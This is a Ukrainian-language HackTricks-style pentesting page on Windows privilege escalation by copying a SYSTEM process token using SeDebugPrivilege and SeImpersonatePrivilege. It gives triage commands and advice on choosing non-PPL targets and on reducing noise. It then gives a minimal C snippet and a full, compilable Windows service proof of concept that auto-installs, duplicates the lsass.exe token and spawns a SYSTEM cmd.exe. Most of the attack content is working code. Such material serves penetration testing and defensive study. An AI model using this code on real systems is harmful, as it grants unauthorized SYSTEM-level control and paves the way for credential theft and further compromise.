# <span class="translation-source-anchor" id="sedebug--seimpersonate---copy-token"></span>SeDebug + SeImpersonate — копіювання токена

{{#include ../../banners/hacktricks-training.md}}

На цій сторінці описано варіант **ручного викрадення токена** , у якому контекст **високого рівня цілісності** , що вже має **`SeDebugPrivilege`** і **`SeImpersonatePrivilege`** , відкриває відповідний процес **SYSTEM** , **дублює його токен** і **запускає новий процес** із цим токеном.

Якщо вам потрібна лише швидка оболонка `SYSTEM` із привілейованого процесу адміністратора, дивіться також:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

Якщо у вас **немає** доступу до дескриптора процесу, але є **`SeImpersonatePrivilege`**, зазвичай простіше скористатися шляхом **іменованого каналу / Potato** :

{{#ref}}
named-pipe-client-impersonation.md
{{#endref}}

{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}

## <span class="translation-source-anchor" id="quick-triage"></span>Швидке сортування

Перш ніж випробовувати копіювання токена, переконайтеся, що поточний процес уже працює в потрібному контексті:

```cmd
whoami /groups | findstr /i "high mandatory"
whoami /priv | findstr /i "SeDebugPrivilege SeImpersonatePrivilege"
```

Notes:

- Саме **`SeDebugPrivilege`** дає змогу відкривати багато **незахищених** процесів SYSTEM, навіть якщо їхній DACL зазвичай не дозволив би вам це зробити.
- Саме **`SeImpersonatePrivilege`** згодом дає змогу практично використовувати **`CreateProcessWithTokenW`** .
- Якщо копіювання токена дає вам лише слабкий або фільтрований токен SYSTEM, просто викрадіть токен з **іншого процесу SYSTEM**.

## <span class="translation-source-anchor" id="pick-the-target-process-carefully"></span>Уважно вибирайте цільовий процес

Зазвичай цю техніку демонструють на прикладі **`lsass.exe`**, але в сучасних версіях Windows це часто **неправильна ціль**:

- Якщо ввімкнено **захист LSA / RunAsPPL** , процес **`lsass.exe`** захищений, і звичайний процес адміністратора з `SeDebugPrivilege` усе одно не зможе його відкрити.<sup>[[2]](#references)</sup>
- Надавайте перевагу **процесам SYSTEM без захисту PPL** , наприклад **`winlogon.exe`**, **`wininit.exe`**, **`services.exe`** або ранньому екземпляру **`svchost.exe`** .
- **Захищені процеси** та деякі спеціальні процеси, як-от **`System`** або **`csrss.exe`** , не є реалістичними цілями для цієї техніки в режимі користувача.
- Запустіть **Process Hacker / Process Explorer** із підвищеними правами, щоб перевірити, чи має токен цільового процесу потрібні вам привілеї, перш ніж дублювати його.

## <span class="translation-source-anchor" id="api-details-that-matter-in-practice"></span>Важливі на практиці подробиці API

У багатьох загальнодоступних PoC запитуються **`PROCESS_ALL_ACCESS`** і **`TOKEN_ALL_ACCESS`**, але це створює зайвий шум. На практиці:

- Відкривайте цільовий процес лише з потрібними правами (зазвичай **`PROCESS_QUERY_INFORMATION`** або **`PROCESS_QUERY_LIMITED_INFORMATION`**).
- Відкривайте токен із правами, потрібними для створення процесу: **`TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY`**.
- Використовуйте **`DuplicateTokenEx(..., TokenPrimary, ...)`** , щоб створити **основний токен**; одного токена імперсонізації недостатньо для створення нового процесу.
- Якщо **`CreateProcessWithTokenW`** завершується помилкою **`1314`**, перейдіть на **`CreateProcessAsUserW`**.
- Якщо запускаєте з **служби / сеансу 0**, пам’ятайте, що **`CreateProcessWithTokenW`** залишає дочірній процес у **сеансі викликача**. Якщо потрібна видима оболонка робочого стола, скористайтеся **`CreateProcessAsUserW`** і перенесіть маркер до потрібного сеансу.<sup>[[1]](#references)</sup>

Мінімальний сучасний алгоритм має такий вигляд:

```c
HANDLE hp = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
HANDLE hTok = NULL, hDup = NULL;
OpenProcessToken(hp, TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &hTok);
DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL,
                 SecurityImpersonation, TokenPrimary, &hDup);
CreateProcessWithTokenW(hDup, LOGON_WITH_PROFILE,
                        L"C:\\Windows\\System32\\cmd.exe",
                        NULL, 0, NULL, NULL, &si, &pi);
```

## <span class="translation-source-anchor" id="full-service-poc"></span>Повноцінний PoC служби

Наведений нижче код **використовує привілеї `SeDebugPrivilege` і `SeImpersonatePrivilege`** , щоб скопіювати маркер із **процесу, що працює від імені SYSTEM** і має **усі привілеї маркера**. У цьому випадку код можна скомпілювати й використати як **бінарний файл служби Windows** , щоб перевірити, чи працює цей примітив.<sup>[[3]](#references)</sup>

Основна частина **коду, у якій відбувається підвищення привілеїв** , міститься у функції **`Exploit`** . У цій функції ви побачите, що виконується пошук **`lsass.exe`** , **копіюється його маркер**, а потім цей маркер використовується для запуску нового **`cmd.exe`** з усіма привілеями скопійованого маркера.

На сучасних хостах часто варто замінити **`lsass.exe`** на інший **процес SYSTEM, що не є PPL** , наприклад **`winlogon.exe`**, **`wininit.exe`** або **`services.exe`**.

Інші процеси, що працюють від імені SYSTEM і мають усі або більшість привілеїв маркера: **`services.exe`**, **`svchost.exe`** (деякі з перших), **`wininit.exe`**, **`csrss.exe`**... Пам’ятайте, що зазвичай **не вдасться скопіювати маркер із захищеного процесу**.

```c
// From https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html
#include <windows.h>
#include <tlhelp32.h>
#include <tchar.h>
#pragma comment (lib, "advapi32")

TCHAR* serviceName = TEXT("TokenDanceSrv");
SERVICE_STATUS serviceStatus;
SERVICE_STATUS_HANDLE serviceStatusHandle = 0;
HANDLE stopServiceEvent = 0;

//This function will find the pid of a process by name
int FindTarget(const char *procname) {

	HANDLE hProcSnap;
	PROCESSENTRY32 pe32;
	int pid = 0;

	hProcSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
	if (INVALID_HANDLE_VALUE == hProcSnap) return 0;

	pe32.dwSize = sizeof(PROCESSENTRY32);

	if (!Process32First(hProcSnap, &pe32)) {
			CloseHandle(hProcSnap);
			return 0;
	}

	while (Process32Next(hProcSnap, &pe32)) {
			if (lstrcmpiA(procname, pe32.szExeFile) == 0) {
					pid = pe32.th32ProcessID;
					break;
			}
		}

	CloseHandle(hProcSnap);

	return pid;
}


int Exploit(void) {

    HANDLE hSystemToken, hSystemProcess;
	HANDLE dupSystemToken = NULL;
    HANDLE hProcess, hThread;
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
	int pid = 0;


    ZeroMemory(&si, sizeof(si));
    si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));

	// open high privileged process
	if ( pid = FindTarget("lsass.exe") )
		hSystemProcess = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
	else
		return -1;

	// extract high privileged token
    if (!OpenProcessToken(hSystemProcess, TOKEN_ALL_ACCESS, &hSystemToken)) {
        CloseHandle(hSystemProcess);
        return -1;
    }

	// make a copy of a token
	DuplicateTokenEx(hSystemToken, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &dupSystemToken);

	// and spawn a new process with higher privs
    CreateProcessAsUserA(dupSystemToken, "C:\\windows\\system32\\cmd.exe",
						NULL, NULL, NULL, TRUE, 0, NULL, NULL, &si, &pi);

    return 0;
}


void WINAPI ServiceControlHandler( DWORD controlCode ) {
	switch ( controlCode ) {
		case SERVICE_CONTROL_SHUTDOWN:
		case SERVICE_CONTROL_STOP:
			serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
			SetServiceStatus( serviceStatusHandle, &serviceStatus );

			SetEvent( stopServiceEvent );
			return;

		case SERVICE_CONTROL_PAUSE:
			break;

		case SERVICE_CONTROL_CONTINUE:
			break;

		case SERVICE_CONTROL_INTERROGATE:
			break;

		default:
			break;
	}
	SetServiceStatus( serviceStatusHandle, &serviceStatus );
}

void WINAPI ServiceMain( DWORD argc, TCHAR* argv[] ) {
	// initialise service status
	serviceStatus.dwServiceType = SERVICE_WIN32;
	serviceStatus.dwCurrentState = SERVICE_STOPPED;
	serviceStatus.dwControlsAccepted = 0;
	serviceStatus.dwWin32ExitCode = NO_ERROR;
	serviceStatus.dwServiceSpecificExitCode = NO_ERROR;
	serviceStatus.dwCheckPoint = 0;
	serviceStatus.dwWaitHint = 0;

	serviceStatusHandle = RegisterServiceCtrlHandler( serviceName, ServiceControlHandler );

	if ( serviceStatusHandle ) {
		// service is starting
		serviceStatus.dwCurrentState = SERVICE_START_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do initialisation here
		stopServiceEvent = CreateEvent( 0, FALSE, FALSE, 0 );

		// running
		serviceStatus.dwControlsAccepted |= (SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_RUNNING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		Exploit();
		WaitForSingleObject( stopServiceEvent, -1 );

		// service was stopped
		serviceStatus.dwCurrentState = SERVICE_STOP_PENDING;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );

		// do cleanup here
		CloseHandle( stopServiceEvent );
		stopServiceEvent = 0;

		// service is now stopped
		serviceStatus.dwControlsAccepted &= ~(SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN);
		serviceStatus.dwCurrentState = SERVICE_STOPPED;
		SetServiceStatus( serviceStatusHandle, &serviceStatus );
	}
}


void InstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CREATE_SERVICE );

	if ( serviceControlManager ) {
		TCHAR path[ _MAX_PATH + 1 ];
		if ( GetModuleFileName( 0, path, sizeof(path)/sizeof(path[0]) ) > 0 ) {
			SC_HANDLE service = CreateService( serviceControlManager,
							serviceName, serviceName,
							SERVICE_ALL_ACCESS, SERVICE_WIN32_OWN_PROCESS,
							SERVICE_AUTO_START, SERVICE_ERROR_IGNORE, path,
							0, 0, 0, 0, 0 );
			if ( service )
				CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

void UninstallService() {
	SC_HANDLE serviceControlManager = OpenSCManager( 0, 0, SC_MANAGER_CONNECT );

	if ( serviceControlManager ) {
		SC_HANDLE service = OpenService( serviceControlManager,
			serviceName, SERVICE_QUERY_STATUS | DELETE );
		if ( service ) {
			SERVICE_STATUS serviceStatus;
			if ( QueryServiceStatus( service, &serviceStatus ) ) {
				if ( serviceStatus.dwCurrentState == SERVICE_STOPPED )
					DeleteService( service );
			}
			CloseServiceHandle( service );
		}
		CloseServiceHandle( serviceControlManager );
	}
}

int _tmain( int argc, TCHAR* argv[] )
{
	if ( argc > 1 && lstrcmpi( argv[1], TEXT("install") ) == 0 ) {
		InstallService();
	}
	else if ( argc > 1 && lstrcmpi( argv[1], TEXT("uninstall") ) == 0 ) {
		UninstallService();
	}
	else  {
		SERVICE_TABLE_ENTRY serviceTable[] = {
			{ serviceName, ServiceMain },
			{ 0, 0 }
		};

		StartServiceCtrlDispatcher( serviceTable );
	}

	return 0;
}
```

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Функція CreateProcessWithTokenW (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createprocesswithtokenw)
- [2] [Налаштування додаткового захисту LSA (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/configuring-additional-lsa-protection)
- [3] [Запуск моєї програми як служби (cboard.cprogramming.com) – каркас служби Windows, використаний у PoC](https://cboard.cprogramming.com/windows-programming/106768-running-my-program-service.html)

{{#include ../../banners/hacktricks-training.md}}
